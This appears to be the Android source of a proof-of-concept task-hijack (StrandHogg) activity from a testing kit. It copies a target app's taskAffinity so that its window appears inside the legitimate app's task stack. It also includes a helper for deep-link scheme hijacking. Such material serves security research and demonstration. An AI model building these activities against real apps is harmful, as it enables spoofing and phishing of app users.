package dev.tapkit;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * Hijack de tarefa (StrandHogg).
 *
 * Esta activity declara, no manifesto, a MESMA taskAffinity do alvo escolhido
 * no build. Quando lancada, o sistema a coloca na pilha de tarefas do alvo: a
 * janela aparece dentro do contexto visual do aplicativo legitimo, e a barra
 * de tarefas mostra o alvo, nao o kit.
 *
 * A afinidade e' atributo de manifesto e nao pode ser trocada em runtime, por
 * isso o gerenciador mostra o comando de build por alvo. Este activity apenas
 * confirma, em tela e no log, qual afinidade foi embutida.
 */
public class HijackActivity extends Activity {

    private static final String TAG = "POC-HIJACK";

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        String afinidade = "";
        try {
            afinidade = getPackageManager()
                    .getActivityInfo(getComponentName(), 0)
                    .taskAffinity;
        } catch (Exception e) {
            Log.e(TAG, "sem taskAffinity: " + e.getMessage());
        }
        final String af = afinidade == null ? "" : afinidade;

        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setPadding(48, 48, 48, 48);
        raiz.setBackgroundColor(Color.parseColor("#0B1220"));

        TextView t = new TextView(this);
        t.setTextSize(14);
        t.setTextColor(Color.WHITE);
        t.setText("Task hijack\n\n"
                + "taskAffinity baked into the build:\n" + af
                + "\n\n"
                + "If the affinity above belongs to the target, this window enters "
                + "its task stack. Check with:\n\n"
                + "  adb shell dumpsys activity activities | grep -A2 " + af);
        raiz.addView(t);

        Button bt = new Button(this);
        bt.setText("Open the target on top of the task");
        bt.setOnClickListener(v -> {
            Intent i = getPackageManager().getLaunchIntentForPackage(af);
            if (i != null) {
                startActivity(i);
            }
        });
        raiz.addView(bt);

        setContentView(raiz);

        Log.i(TAG, "activity iniciada; taskAffinity=" + af
                + "; tarefa=" + getTaskId());
    }

    /** Entrada por deep link: demonstra sequestro de esquema. */
    public static Intent deepLink(String esquema) {
        return new Intent(Intent.ACTION_VIEW, Uri.parse(esquema + "://"));
    }
}
